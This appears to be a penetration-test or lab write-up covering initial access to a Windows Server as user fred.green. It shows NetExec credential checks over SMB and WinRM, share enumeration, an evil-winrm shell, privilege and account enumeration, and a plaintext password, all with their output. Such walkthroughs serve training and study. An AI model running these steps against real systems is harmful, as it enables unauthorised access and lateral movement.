# Phase 4 — Initial Access as fred.green

## Goal

Validate the credentials pulled from the KeePass vault and get an interactive shell.

## Commands run

1. Credential validation (SMB)

```bash
nxc smb 10.0.26.184 -u fred.green -p '7ERRI9Q0YEfvJYF'
```

**Results**

```c
SMB         10.0.26.184     445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:False) (SMBv1:False)
SMB         10.0.26.184     445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\fred.green:7ERRI9Q0YEfvJYF
```

2. Credential validation (WinRM)

```bash
nxc winrm 10.0.26.184 -u fred.green -p '7ERRI9Q0YEfvJYF'
```

**Results**

```c
WINRM       10.0.26.184     5985   WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO)
WINRM       10.0.26.184     5985   WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\fred.green:7ERRI9Q0YEfvJYF (Pwn3d!)
```

3. Share enumeration

```bash
nxc smb 10.0.26.184 -u 'fred.green' -p '7ERRI9Q0YEfvJYF' --shares
```

**Results**

```c
SMB         10.0.26.184     445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:False) (SMBv1:False)
SMB         10.0.26.184     445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\fred.green:7ERRI9Q0YEfvJYF
SMB         10.0.26.184     445    WIN-0MTGMLVOBBO  [*] Enumerated shares
SMB         10.0.26.184     445    WIN-0MTGMLVOBBO  Share           Permissions     Type       Remark
SMB         10.0.26.184     445    WIN-0MTGMLVOBBO  -----           -----------     ----       ------
SMB         10.0.26.184     445    WIN-0MTGMLVOBBO  ADMIN$                          DISKTREE   Remote Admin
SMB         10.0.26.184     445    WIN-0MTGMLVOBBO  C$                              DISKTREE   Default share
SMB         10.0.26.184     445    WIN-0MTGMLVOBBO  HR              READ            DISKTREE
SMB         10.0.26.184     445    WIN-0MTGMLVOBBO  IPC$            READ            IPC        Remote IPC
SMB         10.0.26.184     445    WIN-0MTGMLVOBBO  IT              READ,WRITE      DISKTREE
```

4. Post-access enumeration

```bash
dir C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents
```

_Found ssh.lnk —> a shortcut file, interesting because .lnk targets often leak paths, arguments, or credentials when inspected (e.g., via LNKParse or just checking its target/arguments)._

```bash
evil-winrm -i 10.0.26.184 -u fred.green -p '7ERRI9Q0YEfvJYF'
```

```powershell
whoami /priv
```

```
SeChangeNotifyPrivilege        Enabled
SeIncreaseWorkingSetPrivilege  Enabled
```

No `SeImpersonatePrivilege`, no `SeBackupPrivilege` — nothing useful for a quick token-based
privesc.

```powershell
whoami /groups
```

```
BUILTIN\Remote Management Users
BUILTIN\Users
```

Just enough to use WinRM — **not** local admin.

```powershell
net user fred.green
```

```
Comment                  SysAdmin
Local Group Memberships  *Remote Management Use*Users
Global Group memberships *None
```

**Note:** the "Comment: SysAdmin" field is just a free-text description someone set on the
account — it does **not** grant any actual privilege. Don't confuse account metadata with group
membership/role.

## Other local accounts discovered (via `net user fred.green`)

```
Administrator
fred.green          (Comment: SysAdmin — misleading, see above)
jose.castillo
sysadmin            ← actual target account, 10 logons, last used recently
tim.torner          (Comment: Junior HelpDesk)
```
